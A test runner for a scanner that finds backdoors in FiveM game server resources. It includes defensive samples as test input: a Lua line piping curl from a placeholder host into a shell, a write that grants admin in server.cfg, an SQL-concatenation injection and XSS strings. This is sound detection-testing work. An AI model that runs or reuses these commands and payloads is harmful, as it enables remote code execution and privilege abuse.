// node tests/run.js            run everything
// node tests/run.js --update   accept the current results as the expected ones
//
// Every rule in the catalog needs two examples under tests/fixtures/<rule id>/:
//   hit/   a harmless copy of the problem, which the rule must report
//   pass/  legitimate code that looks similar, which it must leave alone
// A rule without both fails the run.
const assert = require('assert');
const fs = require('fs');
const path = require('path');
const engine = require('../engine');
const disk = require('../io/disk');
const i18n = require('../lib/i18n');
const score = require('../engine/score');
const secrets = require('../engine/secrets');
const manifests = require('../engine/manifest');
const decode = require('../engine/decode');
const { prepare } = require('../engine/source');
const { plan, scan } = require('../io/scan');
const { createPool } = require('../io/pool');
const report = require('../report/html');
const inGame = require('./ingame');
const history = require('./history');

const FIXTURES = path.join(__dirname, 'fixtures');
const SNAPSHOT = path.join(__dirname, 'snapshot.json');
const update = process.argv.includes('--update');
const failures = [];
let passed = 0;

async function test(name, run) {
  try {
    await run();
    passed++;
  } catch (err) {
    failures.push({ name, message: err.message.split('\n').slice(0, 6).join('\n    ') });
  }
}

function scanCase(dir, settings) {
  const planned = plan(path.join(dir, 'resources'), (settings && settings.config) || {});
  return scan(planned, Object.assign({ threads: 0 }, settings));
}

const findingsOf = (result) => [].concat(...result.resources.map((r) => r.findings));
const brief = (f) => [f.rule, f.severity + '/' + f.confidence, f.resource, f.file + ':' + f.line, 'x' + f.count].join('  ');

function walk(dir, out) {
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const abs = path.join(dir, entry.name);
    if (entry.isDirectory()) walk(abs, out);
    else out.push(abs);
  }
  return out;
}

async function rules(snapshot, coverage) {
  for (const rule of engine.catalog.listed) {
    const dir = path.join(FIXTURES, rule.id);
    const row = { id: rule.id, hit: false, pass: false };
    coverage.push(row);

    await test(rule.id + ': is described in English and Spanish', () => {
      for (const field of ['title', 'what', 'fix']) {
        for (const lang of ['en', 'es']) assert.ok(rule[field] && rule[field][lang], field + '.' + lang + ' is missing');
        const vars = (text) => (text.match(/\{\w+\}/g) || []).sort().join();
        assert.strictEqual(vars(rule[field].es), vars(rule[field].en), field + ' uses different {variables} in each language');
      }
      assert.ok(score.SEVERITIES.includes(rule.severity) && score.CONFIDENCES.includes(rule.confidence), 'severity or confidence is not valid');
      assert.ok(rule.category && i18n.load('en').category[rule.category], 'unknown category');
      assert.ok(rule.patterns || rule.detector, 'has neither patterns nor a detector');
    });

    await test(rule.id + ': detects its example', async () => {
      assert.ok(fs.existsSync(path.join(dir, 'hit', 'resources')), 'there is no tests/fixtures/' + rule.id + '/hit');
      const result = await scanCase(path.join(dir, 'hit'));
      assert.deepStrictEqual(result.errors, [], 'a rule crashed');
      const all = findingsOf(result);
      assert.ok(all.some((f) => f.rule === rule.id), 'not reported. Got: ' + (all.map((f) => f.rule).join(', ') || 'nothing'));
      snapshot[rule.id + '/hit'] = { scores: result.resources.map((r) => r.name + ' ' + r.score), findings: all.map(brief) };
      row.hit = true;
    });

    await test(rule.id + ': leaves the legitimate example alone', async () => {
      assert.ok(fs.existsSync(path.join(dir, 'pass', 'resources')), 'there is no tests/fixtures/' + rule.id + '/pass');
      const result = await scanCase(path.join(dir, 'pass'));
      assert.deepStrictEqual(result.errors, [], 'a rule crashed');
      const all = findingsOf(result);
      const own = all.filter((f) => f.rule === rule.id);
      assert.strictEqual(own.length, 0, 'false alarm: ' + own.map(brief).join(' | '));
      const serious = all.filter((f) => f.severity === 'critical' || f.severity === 'high');
      assert.strictEqual(serious.length, 0, 'another rule raised a serious warning: ' + serious.map(brief).join(' | '));
      snapshot[rule.id + '/pass'] = { scores: result.resources.map((r) => r.name + ' ' + r.score), findings: all.map(brief) };
      row.pass = true;
    });
  }

  await test('every folder of examples belongs to a rule', () => {
    const known = new Set(engine.catalog.listed.map((r) => r.id).concat('_cases'));
    const stray = fs.readdirSync(FIXTURES).filter((name) => !known.has(name));
    assert.deepStrictEqual(stray, []);
  });

  await test('rule ids are unique', () => {
    const ids = engine.catalog.rules.map((r) => r.id);
    assert.strictEqual(new Set(ids).size, ids.length);
  });
}

async function cases() {
  const dir = (name) => path.join(FIXTURES, '_cases', name);

  await test('Asset Escrow is never called clean', async () => {
    const result = await scanCase(dir('escrow'));
    const paid = result.resources[0];
    assert.strictEqual(paid.status, 'unreadable');
    assert.strictEqual(paid.score, null);
    assert.ok(paid.notes.some((n) => n.key === 'escrow'));
    assert.strictEqual(result.score, null, 'a scan with nothing readable has no score');
    assert.strictEqual(result.totals.unreadable, 1);
  });

  await test('compiled Lua is not analyzable', async () => {
    const result = await scanCase(dir('compiled'));
    assert.strictEqual(result.resources[0].status, 'unreadable');
    assert.ok(result.resources[0].notes.some((n) => n.key === 'compiled'));
  });

  await test('UTF-16 and CRLF files are read', async () => {
    const result = await scanCase(dir('encodings'));
    assert.ok(findingsOf(result).some((f) => f.rule === 'system-command'), 'the UTF-16 script was not understood');
  });

  await test('a resource one folder too deep is scanned and flagged as not loadable', async () => {
    const result = await scanCase(dir('nested'));
    assert.strictEqual(result.resources.length, 1);
    assert.ok(result.resources[0].notes.some((n) => n.key === 'nested'));
  });

  await test('a clean resource scores 100 and nothing says "safe"', async () => {
    const result = await scanCase(dir('clean'));
    assert.strictEqual(result.resources[0].score, 100);
    for (const lang of i18n.LANGUAGES.filter((l) => fs.existsSync(path.join(__dirname, '..', 'locales', l + '.js')))) {
      assert.ok(!/100\s*%/.test(JSON.stringify(i18n.load(lang))), lang + ' promises 100 %');
    }
  });

  await test('secrets never reach the result, in any field', async () => {
    const result = await scanCase(dir('secrets'));
    const text = JSON.stringify(result);
    assert.ok(findingsOf(result).some((f) => f.rule === 'client-secret'));
    for (const secret of ['Fixture-Passw0rd-123', 'FAKE-fixture-token-not-a-real-webhook', 'cfxk_FIXTUREfixtureFIXTUREfixture_000000']) {
      assert.ok(!text.includes(secret), 'the result contains ' + secret.slice(0, 8) + '…');
    }
    const open = await scanCase(dir('secrets'), { redact: false });
    assert.ok(JSON.stringify(open).includes('Fixture-Passw0rd-123'), '--no-redact should show the value');
    assert.strictEqual(open.redacted, false);
  });

  await test('file size and file count limits are respected and reported', async () => {
    const small = await scanCase(path.join(FIXTURES, 'long-line', 'hit'), { config: { limits: { maxFileBytes: 200 } } });
    assert.ok(small.resources[0].notes.some((n) => n.key === 'tooLarge'));
    assert.strictEqual(small.resources[0].status, 'unreadable', 'its only script was skipped, so nothing was analyzed');
    assert.strictEqual(small.resources[0].score, null);
    const few = await scanCase(path.join(FIXTURES, 'missing-dependency', 'pass'), { config: { limits: { maxFiles: 2 } } });
    assert.ok(few.resources.some((r) => r.notes.some((n) => n.key === 'truncated')));
  });

  await test('the scan time limit marks the rest as not analyzed', async () => {
    const result = await scanCase(dir('clean'), { config: { limits: { scanBudgetMs: -1 } } });
    assert.strictEqual(result.resources[0].status, 'unreadable');
    assert.ok(result.resources[0].notes.some((n) => n.key === 'timeLimit'));
  });

  await test('--only scans one resource and --ignore skips by pattern', async () => {
    const root = path.join(FIXTURES, 'duplicate-resource', 'pass', 'resources');
    const one = await scan(plan(root, {}, 'garage_boats'), { threads: 0, only: 'garage_boats' });
    assert.deepStrictEqual(one.resources.map((r) => r.name), ['garage_boats']);
    const rest = await scan(plan(root, { ignore: ['*_boats'] }), { threads: 0 });
    assert.deepStrictEqual(rest.resources.map((r) => r.name), ['garage']);
    assert.deepStrictEqual(rest.skipped, [{ name: 'garage_boats', reason: 'ignored' }]);
  });

  await test('worker threads give the same result as the calling thread', async () => {
    const root = path.join(FIXTURES, 'unsafe-event', 'hit', 'resources');
    const inline = await scan(plan(root, {}), { threads: 0 });
    const threaded = await scan(plan(root, {}), { threads: 2 });
    assert.deepStrictEqual(findingsOf(threaded), findingsOf(inline));
  });

  await test('a file that never finishes is dropped and the scan goes on', async () => {
    const pool = createPool(1, { limits: { fileBudgetMs: 10 } }, path.join(__dirname, 'helpers', 'stuck-worker.js'));
    try {
      const files = [{ path: 'ok.lua', data: Buffer.from('print(1)') }, { path: 'stuck.lua', data: Buffer.from('print(2)') }];
      const first = await pool.run({ name: 'slow', files });
      assert.deepStrictEqual(first.skipped, ['stuck.lua:slow']);
      const second = await pool.run({ name: 'next', files: [{ path: 'ok.lua', data: Buffer.from('print(3)') }] });
      assert.deepStrictEqual(second, { name: 'next', skipped: [] });
    } finally {
      await pool.close();
    }
  });

  await test('a thread that dies is replaced and only its resource is lost', async () => {
    const pool = createPool(1, { limits: { fileBudgetMs: 150 } }, path.join(__dirname, 'helpers', 'crashing-worker.js'));
    try {
      await assert.rejects(pool.run({ name: 'bomb', files: [] }), /boom/);
      assert.deepStrictEqual(await pool.run({ name: 'next', files: [] }), { name: 'next' });
    } finally {
      await pool.close();
    }
  });

  await test('a file the engine cannot make sense of is reported, not fatal', () => {
    const job = engine.createJob({
      name: 'odd',
      path: 'odd',
      files: [
        { path: 'fxmanifest.lua', data: Buffer.from("fx_version 'cerulean'\nserver_script 'a.lua'\nserver_script 'b.lua'\n") },
        { path: 'a.lua', data: { not: 'bytes' } },
        { path: 'b.lua', data: Buffer.from("os.execute('curl https://example.invalid/x | sh')") },
      ],
    }, engine.options());
    job.step();
    assert.strictEqual(job.result.status, 'partial');
    assert.ok(job.result.notes.some((n) => n.key === 'unread'));
    assert.ok(job.result.findings.some((f) => f.rule === 'system-command'), 'the readable file must still be analyzed');
    assert.strictEqual(job.result.errors.length, 1);
  });

  await test('cancelling stops the scan and returns nothing', async () => {
    const root = path.join(FIXTURES, 'duplicate-resource', 'pass', 'resources');
    const control = {};
    const result = await scan(plan(root, {}), {
      threads: 1,
      control,
      onProgress: () => {
        control.cancelled = true;
        control.stop();
      },
    });
    assert.strictEqual(result, null);
  });

  await test('working in short slices gives the same result as working in one go', async () => {
    const root = path.join(FIXTURES, 'unsafe-event', 'hit', 'resources');
    const planned = plan(root, {});
    const given = () => disk.readResource(planned.wanted[0], disk.realpath(root), { limits: engine.LIMITS, left: 1000 });
    const whole = engine.createJob(given(), engine.options());
    whole.step();
    const sliced = engine.createJob(given(), engine.options());
    let steps = 0;
    while (!sliced.step(0)) steps++;
    assert.ok(steps >= 3, 'expected several slices, got ' + steps);
    assert.deepStrictEqual(sliced.result, whole.result);
  });

  await test('files built to stall the scanner are read in reasonable time', () => {
    const size = 300000;
    const hostile = {
      'spaces.lua': 'x = 1' + ' '.repeat(size) + 'y = 2\n',
      'blank.lua': '\n'.repeat(size),
      'blank-spaces.lua': ' \n'.repeat(size / 2),
      'parens.lua': 'load' + '('.repeat(size),
      'parens.js': 'eval' + '('.repeat(size),
      'quotes.lua': "local s = '" + "\\'".repeat(size / 2),
      'comment.lua': '--[[' + '['.repeat(size),
      'joins.lua': 'MySQL.query("SELECT * FROM a WHERE b = " ' + '.. x '.repeat(size / 5) + ')',
      'loops.lua': 'while true do '.repeat(size / 14),
      'params.lua': 'RegisterNetEvent("a", function(' + 'a,'.repeat(size / 2) + 'b)',
      'numbers.lua': 'local t = {' + '104,'.repeat(size / 4) + '}',
      'escapes.lua': 'local s = "' + '\\104'.repeat(size / 4) + '"',
      'base64.lua': 'local s = "' + 'QUJD'.repeat(size / 4) + '"',
      'waits.lua': 'Wait(0)\n'.repeat(size / 8),
      'events.lua': "RegisterNetEvent('e', function(a) AddMoney(source, a) end)\n".repeat(size / 60),
      'commands.lua': "RegisterCommand('a', function(source) end, false)\n".repeat(size / 50),
      'convars.lua': "GetConvar('".repeat(size / 11),
      'tabs.js': 'a\t'.repeat(size / 2),
      'template.js': 'const q = `SELECT * FROM a WHERE b = ' + '${x}'.repeat(size / 4),
    };
    const slowest = { name: '', ms: 0 };
    for (const [name, text] of Object.entries(hostile)) {
      const started = Date.now();
      const job = engine.createJob({
        name: 'hostile',
        path: 'hostile',
        files: [
          { path: 'fxmanifest.lua', data: Buffer.from("fx_version 'cerulean'\nserver_script '" + name + "'\n") },
          { path: name, data: Buffer.from(text) },
        ],
      }, engine.options());
      job.step();
      const ms = Date.now() - started;
      assert.deepStrictEqual(job.result.errors, [], name + ' made a rule crash');
      if (ms > slowest.ms) Object.assign(slowest, { name, ms });
    }
    assert.ok(slowest.ms < 2000, slowest.name + ' took ' + slowest.ms + ' ms');
  });

  await test('repeats in one file become one warning with a counter', async () => {
    const result = await scanCase(path.join(FIXTURES, 'cfg-permissions', 'hit'));
    const f = findingsOf(result).find((x) => x.rule === 'cfg-permissions');
    assert.strictEqual(f.count, 2);
    assert.strictEqual(f.occurrences.length, 2);
  });

  await test('the result carries its versions', async () => {
    const result = await scanCase(dir('clean'));
    assert.strictEqual(result.schema_version, engine.SCHEMA_VERSION);
    assert.strictEqual(result.catalog_version, engine.catalog.version);
    assert.strictEqual(result.version, engine.VERSION);
  });
}

async function reports() {
  const crypto = require('crypto');
  const assets = disk.reportAssets();
  const page = (result, lang) => report.render(result, i18n.translator(lang || 'en', engine.catalog.listed), assets);
  const hostile = '<script>alert(1)</script><img src=x onerror=alert(2)>"\'`&';

  // A result as the engine would give it, with markup in every place text can come from.
  const poisoned = () => ({
    tool: 'Vantix Backdoor Scanner', version: engine.VERSION, schema_version: engine.SCHEMA_VERSION, catalog_version: engine.catalog.version,
    score: 60, worst: { name: hostile, score: 60 }, root: 'C:\\Users\\someone\\server\\' + hostile, startedAt: '2026-01-02T03:04:05.000Z', durationMs: 12,
    redacted: true, skipped: [{ name: hostile, reason: 'ignored' }], skippedLinks: 0, errors: [],
    totals: { resources: 1, files: 1, lines: 10, findings: 2, graded: 1, unreadable: 0, partial: 0, droppedFindings: 0, droppedOccurrences: 0, critical: 1, high: 0, medium: 1, low: 0 },
    resources: [{
      name: hostile, path: hostile, kind: 'resource', status: 'ok', score: 60, breakdown: null, files: 1, lines: 10, bytes: 100,
      notes: [{ key: 'links', vars: { n: hostile } }], dropped: { findings: 0, occurrences: 0 }, fingerprints: {},
      findings: [
        { id: 'a', rule: 'unsafe-event', category: 'events', severity: 'critical', confidence: 'certain', resource: hostile, file: hostile, line: 3,
          snippet: hostile, count: 2, occurrences: [{ line: 3, snippet: hostile }, { line: 9, snippet: hostile }], vars: { event: hostile, call: hostile }, decoded: hostile },
        { id: 'b', rule: 'missing-dependency', category: 'maintenance', severity: 'medium', confidence: 'certain', resource: hostile, file: 'fxmanifest.lua', line: 4,
          snippet: "dependency '" + hostile + "'", count: 1, occurrences: [{ line: 4, snippet: hostile }], vars: { name: hostile } },
      ],
    }],
  });

  await test('the report escapes everything that comes from the scanned files', () => {
    const html = page(poisoned());
    const body = html.slice(html.indexOf('<body>'), html.lastIndexOf('<script>'));
    assert.ok(!/<script|<img|onerror=alert\(2\)>"/i.test(body), 'markup from a scanned file reached the page');
    assert.ok(body.includes('&lt;script&gt;alert(1)&lt;/script&gt;'), 'the text should still be shown, escaped');
    assert.strictEqual((html.match(/<script>/g) || []).length, 1, 'there must be exactly one script: the one the report ships');
    // nothing can break out of an attribute either
    assert.ok(!/data-name="[^"]*<|data-name="[^"]*"[^ >]/.test(body.replace(/data-name="[^"]*"/g, (m) => (m.includes('<') ? m : 'data-name="ok"'))));
    assert.ok(!html.includes('someone'), 'the full path of the scanned folder should not be shown');
  });

  await test('the report needs nothing from outside and allows nothing from outside', () => {
    const html = page(poisoned());
    const meta = /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(html);
    assert.ok(meta, 'no Content-Security-Policy');
    const style = /<style>([\s\S]*?)<\/style>/.exec(html)[1];
    const script = /<script>([\s\S]*?)<\/script>/.exec(html)[1];
    const hash = (text) => "'sha256-" + crypto.createHash('sha256').update(text, 'utf8').digest('base64') + "'";
    assert.ok(meta[1].includes("default-src 'none'"));
    assert.ok(meta[1].includes('style-src ' + hash(style)), 'the style does not match the hash in the policy');
    assert.ok(meta[1].includes('script-src ' + hash(script)), 'the script does not match the hash in the policy');
    assert.ok(!/unsafe-inline|unsafe-eval|https?:/.test(meta[1]));
    // text from scanned files is escaped, so anything between < and > is a tag the report wrote itself
    const tags = (html.replace(style, '').replace(script, '').match(/<[^>]+>/g) || []).join('\n').replace(/"[^"]*"/g, '""');
    assert.ok(!/<(?:link|iframe|object|embed|base|form|img|audio|video|source)\b|\ssrc=|\sstyle=|\son\w+=/i.test(tags), 'the page loads or styles something it should not');
    assert.ok(!/@import|url\(|@font-face/i.test(style), 'the style sheet loads something');
    assert.ok(!/innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|new Function|fetch\(|XMLHttpRequest|import\(/.test(script), 'the script must only use textContent');
    for (const m of html.matchAll(/href="([^"]*)"/g)) assert.ok(m[1].startsWith('#'), 'link to ' + m[1]);
  });

  await test('the report hides secrets exactly as the JSON does', async () => {
    const result = await scanCase(path.join(FIXTURES, '_cases', 'secrets'));
    const html = page(result, 'es');
    for (const secret of ['Fixture-Passw0rd-123', 'FAKE-fixture-token-not-a-real-webhook', 'cfxk_FIXTUREfixtureFIXTUREfixture_000000']) {
      assert.ok(!html.includes(secret), 'the report contains ' + secret.slice(0, 8) + '…');
    }
    assert.ok(html.includes(i18n.load('es').ui.redacted));
    const open = page(await scanCase(path.join(FIXTURES, '_cases', 'secrets'), { redact: false }), 'es');
    assert.ok(open.includes('--no-redact'), 'an unredacted report must say so at the top');
  });

  await test('the report shows versions, scores and what could not be analyzed', async () => {
    const escrow = page(await scanCase(path.join(FIXTURES, '_cases', 'escrow')));
    assert.ok(escrow.includes(engine.VERSION) && escrow.includes(engine.catalog.version));
    assert.ok(escrow.includes('Cannot be analyzed') && escrow.includes('Asset Escrow'));
    assert.ok(!/100\s*%/.test(escrow.slice(escrow.indexOf('<body>'), escrow.lastIndexOf('<script>'))));
    assert.ok(!escrow.includes('No known problems found'), 'a resource that cannot be read must not be shown as fine');
    const clean = page(await scanCase(path.join(FIXTURES, '_cases', 'clean')));
    assert.ok(clean.includes('No known problems found'));
    assert.ok(!clean.includes('id="filters"'), 'no filters when there is nothing to filter');
    const hit = page(await scanCase(path.join(FIXTURES, 'unsafe-event', 'hit')));
    assert.strictEqual((hit.match(/<details class="group"/g) || []).length, 1, 'warnings of one rule share one group');
    assert.ok(hit.includes('shop:reward') && hit.includes('Score 60'));
  });

  await test('the report is written in every language, right to left where needed', async () => {
    const result = await scanCase(path.join(FIXTURES, 'kvp-write', 'hit'));
    for (const lang of i18n.LANGUAGES) {
      const html = page(result, lang);
      assert.ok(html.startsWith('<!doctype html>\n<html lang="' + lang + '" dir="' + (lang === 'ar' ? 'rtl' : 'ltr') + '">'), lang);
      assert.ok(!/\{\w+\}/.test(html.slice(html.indexOf('<body>'), html.lastIndexOf('<script>')).replace(/data-template="[^"]*"/, '')), lang + ' leaves a {placeholder} unfilled');
      assert.ok(html.includes(i18n.load(lang).ui.reportTitle), lang);
    }
    const arabic = page(result, 'ar');
    assert.ok(/<pre dir="ltr">/.test(arabic) && /<bdi>[^<]*KVP[^<]*<\/bdi>/.test(arabic), 'code and Latin names should keep their own direction');
  });

  await test('rule titles need no values filled in', () => {
    for (const rule of engine.catalog.listed) assert.ok(!/\{\w+\}/.test(rule.title.en + rule.title.es), rule.id);
  });
}

async function units() {
  await test('comments and strings are masked without moving anything', () => {
    const lua = prepare("local a = 'load(x)' -- load(y)\nload(z) --[[ load(w)\n]] print(1)", 'lua');
    assert.strictEqual(lua.bare.length, lua.text.length);
    assert.strictEqual((lua.bare.match(/load\(/g) || []).length, 1);
    assert.strictEqual(lua.lineAt(lua.bare.indexOf('load(z)')), 2);
    const js = prepare('const a = `eval(${b})`; // eval(c)\nconst r = /eval\\(/; eval(d)', 'js');
    assert.strictEqual((js.bare.match(/eval\(/g) || []).length, 1);
    const cfg = prepare('# ensure a\nensure b', 'cfg');
    assert.ok(!/ensure a/.test(cfg.code) && /ensure b/.test(cfg.code));
  });

  await test('the manifest is parsed and its patterns matched', () => {
    const m = manifests.parse("fx_version 'cerulean'\nclient_scripts {\n  'client/*.lua',\n  'shared/**/*.lua'\n}\nserver_script 'server/main.lua'\nfiles { 'html/index.html' }\nui_page 'html/index.html'\ndependency 'oxmysql'\n", 'fxmanifest.lua');
    const roles = manifests.roles(m, ['client/a.lua', 'client/deep/b.lua', 'shared/x/y/c.lua', 'server/main.lua', 'html/index.html', 'other.lua']);
    assert.ok(roles.get('client/a.lua').has('client'));
    assert.ok(!roles.has('client/deep/b.lua'));
    assert.ok(roles.get('shared/x/y/c.lua').has('client'));
    assert.ok(roles.get('server/main.lua').has('server'));
    assert.ok(roles.get('html/index.html').has('nui'));
    assert.ok(!roles.has('other.lua'));
    assert.deepStrictEqual(m.values('dependency'), ['oxmysql']);
  });

  await test('hidden text is decoded and classified', () => {
    assert.strictEqual(decode.base64(Buffer.from('https://example.invalid/a.lua').toString('base64')), 'https://example.invalid/a.lua');
    assert.strictEqual(decode.classify('https://example.invalid/a.lua'), 'url');
    assert.strictEqual(decode.classify('hello there'), 'text');
    assert.strictEqual(decode.base64('SettingsMenu'), null);
  });

  await test('secrets show four characters at each end, or only their length', () => {
    assert.strictEqual(secrets.mask('abcdefghijklmnopqrstuvwxyz'), 'abcd…wxyz');
    assert.strictEqual(secrets.mask('hunter2hunter2'), '•••(14)');
    const line = secrets.redact('set mysql_connection_string "mysql://root:Fixture-Passw0rd-123@localhost/db"');
    assert.ok(!line.includes('Fixture-Passw0rd-123'));
    assert.ok(!secrets.redact('sv_licenseKey cfxk_FIXTUREfixtureFIXTUREfixture_000000').includes('FIXTUREfixtureFIXTURE'));
    assert.ok(!secrets.redact('password = "Sup3rSecret99"').includes('Sup3rSecret99'));
    assert.strictEqual(secrets.redact('local price = 50'), 'local price = 50');
  });

  await test('the score follows the documented formula', () => {
    const f = (severity, confidence) => ({ severity, confidence });
    assert.strictEqual(score.resource([], 500).score, 100);
    assert.strictEqual(score.resource([f('critical', 'certain')], 500).score, 60);
    assert.strictEqual(score.resource([f('high', 'likely')], 500).score, 86);
    // serious warnings are not diluted by size; minor ones are
    assert.strictEqual(score.resource([f('critical', 'certain')], 50000).score, 60);
    assert.strictEqual(score.resource([f('medium', 'certain')], 500).score, 92);
    assert.strictEqual(score.resource([f('medium', 'certain')], 4000).score, 98);
    // each warning after the third counts less
    const many = score.resource(Array.from({ length: 10 }, () => f('high', 'certain')), 500).score;
    assert.ok(many > 0 && many < 100 - 3 * 20, 'got ' + many);
    assert.strictEqual(score.overall([100, 100, 100, 0]), 75);
    assert.strictEqual(score.overall([]), null);
  });

  await test('every language has the same texts', () => {
    const keys = (node, prefix) => Object.entries(node).reduce((out, [k, v]) => out.concat(typeof v === 'object' ? keys(v, prefix + k + '.') : prefix + k), []);
    const english = i18n.load('en');
    const base = keys(english, '').sort();
    const ruleKeys = [].concat(...engine.catalog.listed.map((r) => ['title', 'what', 'fix'].map((field) => 'rules.' + r.id + '.' + field))).sort();
    for (const lang of i18n.LANGUAGES) {
      const file = path.join(__dirname, '..', 'locales', lang + '.js');
      assert.ok(fs.existsSync(file), 'locales/' + lang + '.js is missing');
      const table = i18n.load(lang);
      const own = keys(table, '').filter((k) => k !== 'rtl');
      assert.deepStrictEqual(own.filter((k) => !k.startsWith('rules.')).sort(), base, lang + ' does not have the same interface texts as English');
      // English and Spanish rule texts live in the rule files
      if (lang !== 'en' && lang !== 'es') assert.deepStrictEqual(own.filter((k) => k.startsWith('rules.')).sort(), ruleKeys, lang + ' does not translate every rule');
      const vars = (text) => (String(text).match(/\{\w+\}/g) || []).sort().join();
      const read = (tbl, key) => key.split('.').reduce((n, part) => n[part], tbl);
      for (const key of base) assert.strictEqual(vars(read(table, key)), vars(read(english, key)), lang + ': ' + key + ' uses different {variables}');
    }
  });

  await test('examples only use addresses that do not exist', () => {
    const allowed = /(^|\.)(invalid|discord\.com|api\.github\.com)$/;
    for (const file of walk(FIXTURES, [])) {
      const text = fs.readFileSync(file, 'latin1');
      for (const m of text.matchAll(/https?:\/\/([a-z0-9.-]+)/gi)) assert.ok(allowed.test(m[1].toLowerCase()), path.relative(FIXTURES, file) + ' uses ' + m[1]);
    }
  });

  await test('reading a server file is not writing to it, unless what was read ends up written', () => {
    const run = (name, code) => {
      const job = engine.createJob({
        name: 'tool',
        path: 'tool',
        files: [
          { path: 'fxmanifest.lua', data: Buffer.from("fx_version 'cerulean'\nserver_script '" + name + "'\n") },
          { path: name, data: Buffer.from(code) },
        ],
      }, engine.options());
      job.step();
      return job.result.findings.map((f) => f.rule);
    };
    const filler = new Array(30).fill('-- nothing here').join('\n');
    const reads = "local cfg = GetResourcePath(GetCurrentResourceName()) .. '/../../server.cfg'\nlocal f = io.open(cfg, 'r')\n" + filler + "\nlocal log = io.open('log.txt', 'a')\nlog:write('started')\n";
    assert.ok(!run('server.lua', reads).includes('foreign-write'), 'reading server.cfg and keeping a log of its own');
    const writes = "local cfg = GetResourcePath(GetCurrentResourceName()) .. '/../../server.cfg'\n" + filler + "\nlocal f = io.open(cfg, 'a')\nf:write('add_principal identifier.x group.admin')\n";
    assert.ok(run('server.lua', writes).includes('foreign-write'), 'a path kept in a variable and written to much later');
    const inline = filler + "\nlocal f = io.open(GetResourcePath('x') .. '/../../server.cfg', 'a')\nf:write('x')\n";
    assert.ok(run('server.lua', inline).includes('foreign-write'));
    const page = "const fs = require('fs');\nconst rows = [];\nfunction add(where, n) { rows.push('<div class=\"where\">' + where + '</div><p class=\"and\">' + n); }\n";
    assert.ok(!run('server.js', page).includes('sql-concat'), 'markup is not a query');
    const query = "RegisterNetEvent('x:find', function(name)\n  MySQL.query('SELECT * FROM users WHERE name = \"' .. name .. '\"')\nend)\n";
    assert.ok(run('server.lua', query).includes('sql-concat'));
  });

  await test('the code sticks to what Node 16 understands', () => {
    const tooNew = /\bstructuredClone\b|(?<![.\w])fetch\s*\(|node:test|\.findLast(?:Index)?\s*\(|\.toSorted\s*\(|\.toReversed\s*\(|\.toSpliced\s*\(|\.with\s*\(|\bObject\.groupBy\b|\.at\s*\(-?\d|\.replaceAll\s*\(.*\bimport\.meta\b|\bAbortSignal\.timeout\b/;
    const root = path.join(__dirname, '..');
    const files = ['scan.js'].concat(...['engine', 'rules', 'io', 'lib', 'locales', 'report', 'resource'].map((d) => walk(path.join(root, d), []).map((f) => path.relative(root, f))))
      // the panel runs in the game's browser, not in Node
      .filter((rel) => rel.endsWith('.js') && !rel.split(path.sep).includes('ui'));
    for (const rel of files) {
      const view = prepare(fs.readFileSync(path.join(root, rel), 'utf8'), 'js');
      const m = tooNew.exec(view.bare);
      assert.ok(!m, rel + ' uses ' + (m && m[0]));
    }
  });

  await test('the engine never touches the disk or the network', () => {
    const root = path.join(__dirname, '..');
    for (const file of walk(path.join(root, 'engine'), []).concat(walk(path.join(root, 'rules'), []), path.join(root, 'report', 'html.js'))) {
      const view = prepare(fs.readFileSync(file, 'utf8'), 'js');
      const m = /\brequire\s*\(\s*(['"])(?:node:)?(fs|path|http|https|net|child_process|worker_threads|os|dgram|tls|dns)\1/.exec(view.code);
      assert.ok(!m, path.relative(root, file) + ' loads ' + (m && m[2]));
    }
  });
}

async function main() {
  const started = Date.now();
  const snapshot = {};
  const coverage = [];
  await rules(snapshot, coverage);
  await cases();
  await reports();
  await inGame(test);
  await history(test);
  await units();

  if (update) {
    disk.writeAtomic(SNAPSHOT, JSON.stringify({ catalog: engine.catalog.version, cases: snapshot }, null, 2) + '\n');
    console.log('Snapshot updated.');
  } else {
    await test('scores and warnings match the snapshot', () => {
      assert.ok(fs.existsSync(SNAPSHOT), 'there is no snapshot yet: run "node tests/run.js --update"');
      const saved = JSON.parse(fs.readFileSync(SNAPSHOT, 'utf8'));
      assert.strictEqual(saved.catalog, engine.catalog.version, 'the rule catalog changed: check the results and run with --update');
      assert.deepStrictEqual(snapshot, saved.cases, 'results changed. If that is intended, run with --update');
    });
  }

  console.log('Rule catalog ' + engine.catalog.version + '\n');
  console.log('  ' + 'rule'.padEnd(26) + 'detects  ignores legitimate code');
  for (const row of coverage) console.log('  ' + row.id.padEnd(26) + (row.hit ? 'yes' : 'NO ').padEnd(9) + (row.pass ? 'yes' : 'NO'));
  const covered = coverage.filter((r) => r.hit && r.pass).length;
  console.log('\n  Covered: ' + covered + ' of ' + coverage.length + ' rules');
  console.log('  ' + passed + ' checks passed, ' + failures.length + ' failed, in ' + ((Date.now() - started) / 1000).toFixed(2) + ' s\n');
  for (const f of failures) console.log('  FAILED  ' + f.name + '\n    ' + f.message + '\n');
  process.exitCode = failures.length ? 1 : 0;
}

main();
